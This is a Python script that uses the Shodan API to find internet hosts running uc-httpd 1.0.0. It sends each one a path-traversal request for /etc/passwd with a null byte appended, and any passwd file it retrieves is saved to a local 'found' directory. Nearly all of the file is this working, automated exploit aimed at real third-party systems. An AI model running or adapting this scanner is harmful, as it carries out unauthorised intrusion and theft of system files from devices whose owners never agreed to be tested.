#!/usr/bin/env python
#
# uc-http.py
# Search SHODAN for uc-http path traversial.
#
# Author: random_robbie

import shodan
import json
import requests
import sys

# Configuration
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from common import get_api_key, http_url, open_output

# Optionally hardcode your Shodan API key here, or leave empty to use $SHODAN_API_KEY
API_KEY = ""
API_KEY = get_api_key(API_KEY)
SEARCH_FOR = 'Server: uc-httpd 1.0.0'

session = requests.Session()

def grab_file (IP,PORT):
	try:
		print ("[*] Testing: "+IP+" on Port: "+PORT+" [*]")
		headers = {"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8","Upgrade-Insecure-Requests":"1","User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:54.0) Gecko/20100101 Firefox/54.0","Connection":"close","Accept-Language":"en-US,en;q=0.5","Content-Type":"application/x-www-form-urlencoded"}
		response = session.get(http_url(IP, PORT)+"/../../../../../../etc/passwd%00", headers=headers, timeout=15)
		if 'root:' in response.text:
			print ("[*]Got Password File ... Logging to file.[*]")
			text_file = open("./found/"+IP+"passwd.txt", "a")
			text_file.write(""+response.text+"\n")
			text_file.close()
		if '404 File Not Found' in response.text:
			print ("[*] Not Vunerable. [*]")
	except requests.exceptions.Timeout:
		print ("[*] "+IP+" Timeout unable to connect [*]")
	except Exception as e:
		print('Error: %s' % e)



	
	
try:
        # Setup the api
		api = shodan.Shodan(API_KEY)

        # Perform the search
		result = api.search(SEARCH_FOR)

        # Loop through the matches and print each IP
		for service in result['matches']:
				IP = str(service['ip_str'])
				PORT = str(service['port'])
				grab_file (IP,PORT)

				
except Exception as e:
		print('Error: %s' % e)
		sys.exit(1)